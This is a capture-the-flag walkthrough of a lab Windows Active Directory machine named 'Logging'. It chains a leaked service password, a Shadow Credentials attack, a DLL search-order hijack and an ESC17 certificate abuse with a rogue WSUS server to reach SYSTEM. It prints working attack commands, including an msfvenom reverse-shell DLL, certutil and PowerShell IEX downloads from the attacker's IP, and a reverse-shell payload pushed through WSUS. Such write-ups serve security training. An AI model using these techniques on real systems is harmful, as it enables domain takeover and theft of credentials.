---
title: "Logging"
os: Windows
difficulty: Medium
tags: [active-directory, smb, kerberos, protected-users, bloodhound, shadow-credentials, gmsa, dll-hijack, adcs, esc17, wsus, dns-poisoning]
---

**Target:** 10.129.245.130 (DC01.logging.htb)

## Overview

Logging is a medium-difficulty Windows Active Directory machine played from an assumed-breach position with a low-privileged domain account. A world-readable `Logs` share exposes a verbose application trace log containing an old, rotated service-account password. The account, `svc_recovery`, is a member of **Protected Users** (NTLM is refused), but the leaked password — once the year is bumped to the current one — works fine over Kerberos. A fresh BloodHound collection with that account shows `GenericWrite` over a Managed Service Account, `msa_health$`. A **Shadow Credentials** attack against the MSA recovers its NT hash and gives WinRM access. From there, a scheduled task running as `jaylee.clifton` loads a DLL from a world-writable `ProgramData` path — a classic DLL search-order hijack — landing a shell and the user flag. An internal support ticket in that user's home directory reveals the DC has been pointed at a WSUS server (`wsus.logging.htb`) that was never given a DNS record. Adding that record, requesting a server-authentication certificate for `wsus.logging.htb` via the misconfigured `UpdateSrv` template (**ESC17** — enrollee supplies subject), and standing up a rogue WSUS server with that certificate results in code execution as `SYSTEM` when the DC's own `ForceSync` task fires.

## Reconnaissance

### Nmap

```shell
└─$ sudo nmap -sC -sV 10.129.245.130
Starting Nmap 7.95 ( https://nmap.org )
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-16 15:13:43Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: logging.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
8530/tcp open  http          Microsoft IIS httpd 10.0
8531/tcp open  ssl/unknown
9389/tcp open  mc-nmf        .NET Message Framing
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

The usual DC signature — Kerberos, LDAP/Global Catalog, SMB, WinRM on `5985` — identifies `DC01.logging.htb` as the domain controller for `logging.htb`. The two ports worth flagging early are `8530`/`8531`, the default HTTP/HTTPS ports for a **WSUS** server — a strong hint that Windows Update is being served internally and will matter later.

```shell
└─$ echo "10.129.245.130 logging.htb DC01.logging.htb" | sudo tee -a /etc/hosts
```

Port 80 only returns the default IIS landing page — a dead end on its own.

### SMB Enumeration

Using the provided low-privileged credentials (`wallace.everette`):

```shell
└─$ netexec smb 10.129.245.130 -u 'wallace.everette' -p 'Welcome2026@' --shares
SMB   10.129.245.130   445   DC01   [+] logging.htb\wallace.everette:Welcome2026@
SMB   10.129.245.130   445   DC01   Share       Permissions   Remark
SMB   10.129.245.130   445   DC01   ADMIN$                    Remote Admin
SMB   10.129.245.130   445   DC01   C$                        Default share
SMB   10.129.245.130   445   DC01   IPC$        READ          Remote IPC
SMB   10.129.245.130   445   DC01   Logs        READ
SMB   10.129.245.130   445   DC01   NETLOGON    READ          Logon server share
SMB   10.129.245.130   445   DC01   SYSVOL      READ          Logon server share
SMB   10.129.245.130   445   DC01   WSUSTemp                  A network share used by Local Publishing from a Remote WSUS Console Instance.
```

`Logs` is a non-default share, and the `WSUSTemp` comment reinforces that WSUS is in play. Pulled everything from `Logs`:

```shell
└─$ smbclient //10.129.245.130/Logs -U 'logging.htb/wallace.everette%Welcome2026@'
smb: \> recurse ON
smb: \> prompt OFF
smb: \> ls
  Audit_Heartbeat.log               A     1294
  IdentitySync_Trace_20260219.log   A     8488
  Service_State.log                 A      468
  TaskMonitor.log                   A     1170
smb: \> mget *
```

## Credential Leak & Kerberos Workaround

`IdentitySync_Trace_20260219.log` is mostly routine heartbeat noise, but buried in it is a verbose connection-context dump from a failed LDAP bind:

```
[2026-02-09 03:00:03.125] [PID:4102] [Thread:04] VERBOSE - ConnectionContext Dump: { Domain: "logging.htb",
Server: "DC01", SSL: "False", BindUser: "LOGGING\svc_recovery", BindPass: "Em3rg3ncyPa$$2025", Timeout: 30 }
[2026-02-19 03:00:03.488] [PID:4102] [Thread:04] ERROR - System.DirectoryServices.Protocols.LdapException:
   Server error: 8009030C: LdapErr: DSID-0C090569, comment: AcceptSecurityContext error, data 52e, v4563
   Hex Error: 0x31 (LDAP_INVALID_CREDENTIALS)
```

The password `Em3rg3ncyPa$$2025` for `svc_recovery` no longer works as-is — the account has rotated since the log was written — but it follows an obvious `Em3rg3ncyPa$$<year>` pattern, so bumping the year to the current one is the natural guess.

Trying the account directly over SMB/NTLM fails, but not with a normal bad-password error:

```shell
└─$ netexec smb logging.htb -u svc_recovery -p 'Em3rg3ncyPa$$2025'
SMB   10.129.245.130   445   DC01   [-] logging.htb\svc_recovery:Em3rg3ncyPa$$2025 STATUS_ACCOUNT_RESTRICTION
```

`STATUS_ACCOUNT_RESTRICTION` on a DC is the classic sign of **Protected Users** membership — NTLM is disabled for that group, only Kerberos is allowed. Confirmed:

```shell
└─$ nxc ldap logging.htb -u wallace.everette -p 'Welcome2026@' --groups "Protected Users"
LDAP   10.129.245.130   389   DC01   svc_recovery
LDAP   10.129.245.130   389   DC01   Administrator
```

Requesting a TGT over Kerberos with the updated year works:

```shell
└─$ getTGT.py logging.htb/svc_recovery:'Em3rg3ncyPa$$2025'
Kerberos SessionError: KDC_ERR_PREAUTH_FAILED(Pre-authentication information was invalid)

└─$ getTGT.py logging.htb/svc_recovery:'Em3rg3ncyPa$$2026'
[*] Saving ticket in svc_recovery.ccache
└─$ export KRB5CCNAME=svc_recovery.ccache
```

> **Note:** Kerberos is time-sensitive — run `ntpdate -s logging.htb` before requesting tickets, or preauth will fail even with the right password.

### BloodHound — GenericWrite over an MSA

With a valid TGT for `svc_recovery`, ran a fresh BloodHound collection:

```shell
└─$ bloodhound-python -k -u svc_recovery -p 'Em3rg3ncyPa$$2026' -d LOGGING.HTB -ns 10.129.245.130 \
  -dc DC01.LOGGING.HTB -c All
```

`svc_recovery` sits in `Emergency Recovery` and `Protected Users`, and the graph shows full control (`GenericAll`/`GenericWrite`/`WriteOwner`/`AllExtendedRights`/`AddKeyCredentialLink`) over a Managed Service Account, `MSA_HEALTH$` — inherited through group membership.

![BloodHound overview — svc_recovery to MSA_HEALTH$ to DC01](/assets/images/logging-bloodhound-overview.png)

![Inbound edges into MSA_HEALTH$](/assets/images/logging-bloodhound-genericwrite.png)

Other useful groups noted from the graph:

- `IT` — 1 member (`jaylee.clifton`), controls the `UpdateMonitor` binary.
- `WSUS Administrators` / `WSUS Reporters` — both **empty**.
- `Domain Admins` — 2 members.

## Foothold via Shadow Credentials

Write access (`GenericWrite`/`AddKeyCredentialLink`) over `msa_health$` opens the door to a **Shadow Credentials** attack: write our own certificate into `msDS-KeyCredentialLink`, then use PKINIT to request a TGT for the MSA and pull its NT hash out of the PAC.

```shell
└─$ python3 gettgtpkinit.py -cert-pem cert.pem -key-pem priv.pem logging.htb/'msa_health$' \
  msa_health.ccache -dc-ip 10.129.245.130
AS-REP encryption key (you might need this later):
3aa6138443e297533e9190a81b01ba4195ef761d20531f20aa1c15a4c83e202a

└─$ export KRB5CCNAME=msa_health.ccache
└─$ python3 getnthash.py -key 3aa6138443e297533e9190a81b01ba4195ef761d20531f20aa1c15a4c83e202a \
  logging.htb/'msa_health$'
[*] Requesting ticket to self with PAC
Recovered NT Hash
603fc24ee01a9409f83c9d1d701485c5
```

The MSA is a member of `Remote Management Users`, so the recovered hash gets a WinRM shell directly:

```shell
└─$ evil-winrm -i DC01 -u 'MSA_HEALTH$' -H 603fc24ee01a9409f83c9d1d701485c5
*Evil-WinRM* PS C:\Users\msa_health$\Documents> whoami
logging\msa_health$
```

## Lateral Movement — DLL Search-Order Hijack

`msa_health$`'s Documents folder holds `monitor.ps1`, a health-check script for a scheduled task called `UpdateChecker Agent`. The script deliberately talks to the `Schedule.Service` COM object instead of `schtasks`/CIM, because the current account has no rights over those channels — a strong hint for how to enumerate the task itself:

```powershell
$service = New-Object -ComObject "Schedule.Service"
$service.Connect()
$task = $service.GetFolder("\").GetTask("UpdateChecker Agent")
```

The task XML shows the action launching `C:\Program Files\UpdateMonitor\UpdateMonitor.exe` under `jaylee.clifton`'s SID, on a 3-minute repeating trigger. `C:\ProgramData\UpdateMonitor` is writable by `BUILTIN\Users`, and the app's own log shows it looking for a `Settings_Update.zip` there before falling back to a missing `settings_update.dll` — a textbook DLL search-order hijack: drop the zip, let it unpack, and the scheduled task loads the DLL as `jaylee.clifton`.

```c
#include <windows.h>
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        system("powershell -e $B64");
    }
    return TRUE;
}
```

> **Gotcha:** a 64-bit DLL never triggered — the host loads it as a 32-bit process. Rebuilding with `msfvenom -p windows/shell_reverse_tcp -f dll` (x86) fixed it.

```shell
└─$ msfvenom -p windows/shell_reverse_tcp LHOST=10.10.15.185 LPORT=4444 -f dll -o settings_update.dll
└─$ zip -j Settings_Update.zip settings_update.dll
```

> **Gotcha:** `evil-winrm upload` mangled the destination path unless the backslashes were doubled — `upload Settings_Update.zip C:\\ProgramData\\UpdateMonitor\\Settings_Update.zip`.

Within one 3-minute task cycle, the handler caught a shell:

```shell
C:\Windows\system32>whoami
logging\jaylee.clifton
```

```shell
C:\Users\jaylee.clifton\Desktop>type user.txt
033d504d446b7269527fa7b887915879
```

**User Flag:** `033d504d446b7269527fa7b887915879`

## Privilege Escalation — ESC17 & Rogue WSUS

### The WSUS Ticket

`jaylee.clifton`'s `Documents\Tickets` folder holds an exported support ticket. The internal notes explain that this host was pointed at a staging WSUS endpoint, `wsus.logging.htb`, that DNS was never updated for it, and that a `ForceSync` scheduled task hammers Windows Update every two minutes regardless — with an explicit "do not touch the trigger settings."

```shell
PS C:\Users\jaylee.clifton\Documents\Tickets> nslookup wsus.logging.htb
*** localhost can't find wsus.logging.htb: Non-existent domain
```

This is a rogue-WSUS setup waiting to happen: point `wsus.logging.htb` at the attack box, serve a malicious "update" over HTTPS on `8531`, and let the DC's own `ForceSync` task pull and execute it as `SYSTEM`. Since WSUS traffic here is TLS, a certificate the DC will actually trust for `wsus.logging.htb` is needed — that's where the `UpdateSrv` certificate template comes in (**ESC17**: enrollee supplies subject + server-authentication EKU, enrollable only by `IT`), and `jaylee.clifton` is a member of `IT`.

Confirmed the enrollment path with Adalanche, tracing the edge from the `IT` group straight to the `UpdateSrv` template via a 100% `CertificateEnroll` right:

![Adalanche — IT group to UpdateSrv template enrollment edge](/assets/images/logging-adalanche-esc17.png)

### Getting a Certificate as jaylee.clifton

Pulled `Certify.exe` onto the box and requested a `User`-template certificate to recover jaylee's NT hash via UnPAC-the-hash:

```shell
C:\Users\jaylee.clifton\Documents\Tickets>certutil -urlcache -split -f \
  "http://10.10.15.185:8080/Certify.exe" C:\Windows\Temp\Certify.exe

C:\Users\jaylee.clifton\Documents\Tickets>C:\Windows\Temp\Certify.exe request \
  /ca:DC01.logging.htb\logging-DC01-CA /template:User
[*] CA Response : The certificate had been issued.
```

```shell
└─$ openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" \
  -export -out cert.pfx

└─$ certipy-ad auth -pfx cert.pfx -domain logging.htb -dc-ip 10.129.245.130
[*] Got hash for 'jaylee.clifton@logging.htb': aad3b435b51404eeaad3b435b51404ee:1abff5519c569c11dc713706b4a15ae0
```

### Requesting the UpdateSrv Certificate (ESC17)

With the hash for `jaylee.clifton`, requested a certificate from the vulnerable `UpdateSrv` template with `-dns wsus.logging.htb`, supplying a subject the template should never have allowed:

```shell
└─$ certipy-ad req -u 'jaylee.clifton@logging.htb' -hashes :1abff5519c569c11dc713706b4a15ae0 \
  -ca 'logging-DC01-CA' -template 'UpdateSrv' -dns 'wsus.logging.htb' -dc-ip 10.129.245.130
[*] Got certificate with DNS Host Name 'wsus.logging.htb'
[*] Saving certificate and private key to 'wsus.pfx'
```

```shell
└─$ certipy-ad cert -pfx wsus.pfx -nokey -out wsus.crt
└─$ certipy-ad cert -pfx wsus.pfx -nocert -out wsus.key
└─$ cat wsus.key wsus.crt > wsus_combined.pem
```

### DNS Poisoning

From the `jaylee.clifton` shell, used a DNS-update helper to create the missing `wsus` A record, pointing it at the attack box:

```powershell
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.15.185:8080/Invoke-DNSUpdate.ps1'); `
  Invoke-DNSUpdate -DNSType A -DNSName wsus -DNSData 10.10.15.185 -Verbose"
```

### Standing Up the Rogue WSUS Server

Installed `wsuks` in a virtualenv and served it with the ESC17 certificate on the standard WSUS TLS port, instructing it to push `PsExec64.exe` with an encoded reverse-shell command:

```shell
└─$ python3 -m venv wsus_venv && source wsus_venv/bin/activate
└─$ pip3 install wsuks
└─$ cp -r /usr/lib/python3/dist-packages/nftables wsus_venv/lib/python3.13/site-packages/

└─$ sudo wsus_venv/bin/wsuks --serve-only --tls-cert wsus_combined.pem --WSUS-Port 8531 \
  -I tun0 -e PsExec64.exe -c "-accepteula -s powershell -e <B64>"
```

When the DC's `ForceSync` task fired again, it trusted the certificate for `wsus.logging.htb`, pulled the fake update, and ran it via PsExec as `SYSTEM`:

```shell
C:\Windows\system32>whoami
nt authority\system
```

**Root Flag:** recovered from `C:\Users\toby.brynleigh\Desktop\root.txt`

## Key Takeaways

- Verbose application/trace logs on world-readable shares are a common leak vector — always check for old, rotated credentials even if they don't work as-is; predictable rotation patterns (like a trailing year) are worth guessing.
- `STATUS_ACCOUNT_RESTRICTION` on a DC is a strong signal of **Protected Users** membership — NTLM will be refused outright, but Kerberos still works.
- `GenericWrite`/`AddKeyCredentialLink` over any account or MSA is enough for a **Shadow Credentials** attack via `msDS-KeyCredentialLink` and PKINIT — no password needed.
- Scheduled tasks that load DLLs from writable `ProgramData` paths are a reliable privilege pivot; watch for architecture mismatches (32-bit vs 64-bit) when a payload doesn't fire.
- **ESC17** (enrollee-supplies-subject + server-auth EKU) turns any enrollable identity into an arbitrary-hostname TLS certificate — dangerous when paired with a service like WSUS that trusts its own PKI implicitly.
- A scheduled task with "do not touch the trigger settings" in its change history is usually hiding exactly the kind of misconfiguration worth chasing.
